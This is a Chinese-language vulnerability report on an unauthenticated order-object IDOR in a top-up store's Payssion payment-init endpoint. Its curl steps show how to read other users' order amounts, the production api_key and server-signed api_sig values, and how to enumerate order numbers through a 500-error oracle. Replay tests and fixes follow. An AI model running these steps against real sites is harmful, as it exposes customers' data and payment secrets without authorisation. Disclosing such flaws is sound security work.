# Payssion 充值初始化：鉴权前解引用订单对象（跨账户金额 + api_key + api_sig）

## 一句话

`POST /index.php/payssion/init` 在**鉴权之前**读完整个 order 对象再渲染支付参数，不校验订单归属、不要求任何会话。零 Cookie 即可：

1. 读到**任意他人订单的真实应付金额与币种**；
2. 读到站点**生产支付 api_key**；
3. 拿到服务端用生产密钥对该订单签发的 **api_sig**（等于一个"给任意 pm_id 盖真章"的签名签发器）；
4. 用「200 有数据 / 500 `currency_code on null`」构成**订单号存在性 oracle**。

> 与同站 `GET /orders/{号}?email=`（kb: hctopup-store-orders-email-param-order-detail-idor）和
> `GET /dg/checked_success/{号}`（kb: hctopup-dg-checked-success-unauth-order-email-confirm-pii）
> 是三条**不同入口、不同参数、不同泄露字段**的洞，不要合并。

## 前置条件

- 零账号、零 Cookie、零 Token。
- 一个真实订单号：格式 `YYYYMMDD` + 5 位数字。
- 匿名 CSRF token：Laravel 对匿名会话也下发，取自 `GET /checkout` 页面的
  `<meta name="csrf-token" content="...">`。
- 直连目标（本环境需经出口代理时用 `--proxy` / `proxies=`）；**先做正控**（`GET /api/products` 200 + 固定字节）
  排除代理改写导致的假阴性。
- 每档用**新会话**并复核 `GET /account` 正文含 `Sign In`，证明全程未登录。

## 复现步骤

### 0) 取匿名 CSRF token + 确认未登录

```bash
B=https://<TARGET>
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
curl -sS -A "$UA" "$B/checkout" -o checkout.html -w '%{http_code} %{size_download}\n'
grep -o 'name="csrf-token" content="[^"]*"' checkout.html
grep -c 'Sign In' checkout.html        # 必须 >0
```

判据：200；有 csrf-token；正文含 `Sign In`。

### 1) 核心发：零 Cookie 读他人订单金额 + 取签名

```bash
T=$(grep -o 'name="csrf-token" content="[^"]*"' checkout.html | sed 's/.*content="//;s/"//')
curl -sS -A "$UA" -X POST "$B/index.php/payssion/init" \
  -H 'Content-Type: application/json' -H "X-CSRF-TOKEN: $T" \
  -d '{"order_id":"<他人真实单号>"}' -o init.json -w '%{http_code} %{size_download}\n'
```

期望：`200 / ~5160B`，结构：

```json
{
  "api_key": "<REDACTED 生产 key，形如 live_<16hex>>",
  "pm_id": "fpx_my",
  "amount": "0.77",
  "currency": "USD",
  "order_id": "<单号>",
  "api_sig": "<32hex>",
  "notify_url": "https://<host>/callback/payssion/capture",
  "return_url": "https://<host>/payssion/result",
  "pms": ["…32 条渠道…"]
}
```

**判据**：`amount` 必须与订单详情页/订单邮件里的应付金额**逐单吻合**（实测 5 单：0.77 / 1.54 / 0.77 / 0.00 / 0.00）。
不吻合 → 跨账户读金额不成立。

### 2) 存在性 oracle（负半侧）

```bash
curl -sS -A "$UA" -X POST "$B/index.php/payssion/init" \
  -H 'Content-Type: application/json' -H "X-CSRF-TOKEN: <新会话 token>" \
  -d '{"order_id":"9999999999"}' -w '\n[%{http_code} %{size_download}]\n'
```

期望：`500 / 75B` + `{"code":500,"message":"Attempt to read property \"currency_code\" on null"}`。

**二分**：真实单号 200/5160B ↔ 不存在单号（含真实单号 ±1 邻号）500/75B。
实测 8 档不存在号全部 500/75B。这条让「订单号是否存在」可零成本枚举。

### 3) pm_id 不受签名域约束

```bash
# 同一单号，pm_id 依次换 32 个真实渠道、card_ae、unionpay_cn、NOTEXIST、空串
-d '{"order_id":"<真实单号>","pm_id":"NOTEXIST"}'
```

实测 35 档全部 200：`pm_id` 原样回显、各出不同 `api_sig`、`amount` 恒为订单真值。
⇒ 签名域只覆盖订单字段，不含 `pm_id` 白名单；但**金额不可由客户端改写**（改 amount 不改单号不会改变回显金额）。

### 4) 次要 oracle：result 页

```bash
curl -sS -A "$UA" "$B/payssion/result?order_id=<真实单号>" -D -   # 302 -> /orders/<单号>/pay
curl -sS -A "$UA" "$B/payssion/result?order_id=9999999999"         # 200 / 28B，原样反射文案
curl -sS -A "$UA" "$B/payssion/result"                             # 200 / 18B
```

### 5) 边界（必做，用来把结论钉在"信息泄露"而不是"支付绕过"）

用第 1 步拿到的**合法** api_sig 重放回调：

```bash
curl -sS -A "$UA" -X POST "$B/callback/payssion/capture" \
  -H 'Content-Type: application/json' \
  -d '{"api_key":"<从 init 取得>","pm_id":"fpx_my","amount":"0.77","currency":"USD",
       "order_id":"<单号>","api_sig":"<从 init 取得>"}' -w '\n[%{http_code} %{size_download}]\n'
```

实测 8 类变体（json / form、带 / 不带 Cookie、带 / 不带 `/index.php` 前缀、改 amount 保 sig、
跨单调换 sig、加 `state`/`status`）**全部 200 / 12B「支付失败」**，订单回读恒 `Unpaid`。
⇒ 本报告不主张支付翻转。

## 判据表

| 响应 | 语义 |
|---|---|
| 200 / ~5160B，含 api_key + amount + api_sig + pms | **成立**：跨账户读金额 + 签名签发 |
| 500 / 75B `currency_code on null` | 单号不存在（oracle 负半侧） |
| 200 但 amount 与订单页不符 | 跨账户读金额不成立（改口径或判假） |
| 419 / 401 / 302 登录页 | CSRF 失效或该站该路径已挂鉴权（换新会话重试；持久出现即已修复） |
| 404 / 548B 或 000 超时 | 打到 CDN 边缘 / 代理改写，先换通道做正控 |

## 失败常见原因

1. **CSRF 没取或复用了别人的会话 token** → 419。每档开新会话重取。
2. **用了假单号就判"接口无洞"** → 假单号本来就该 500/75B，必须先用**真实**单号拿到 200 那半侧。
3. **以为能改金额** → 金额由订单对象决定，改 `amount` 字段无效；这是"读 + 签名"，不是"改价"。
4. **以为拿到签名就能上分** → capture 侧仍会拒（本环境 8 变体全「支付失败」），除非目标站另有回调验签缺陷。
5. **走了会改写响应的代理** → 必须先跑正控（`GET /api/products` 200 固定字节）再判阴性。

## 影响与边界

- **成立**：跨账户订单金额/币种/存在性泄露；生产支付 `api_key` 泄露；服务端为任意 `pm_id`
  签发合法 `api_sig`（签名域过宽，`pm_id` 未绑定）。
- **不成立**：订单状态翻转、零元支付、发卡。本轮已用合法签名重放全部被拒。
- 定级 medium：单点信息泄露 + 密钥/签名面暴露，但未升级为资金动作。

## 修复面

- `/index.php/payssion/init` 必须先绑定会话 + 校验订单归属（`order.user_id === auth()->id()`），
  再取对象；未登录直接 401。
- 对 `pm_id` 做渠道白名单并纳入签名域；不要回显生产 `api_key`（前端只用公开的 merchant 标识）。
- 订单不存在应统一返回 404，而不是让 PHP 抛 `property on null` 的 500（同时消除 oracle）。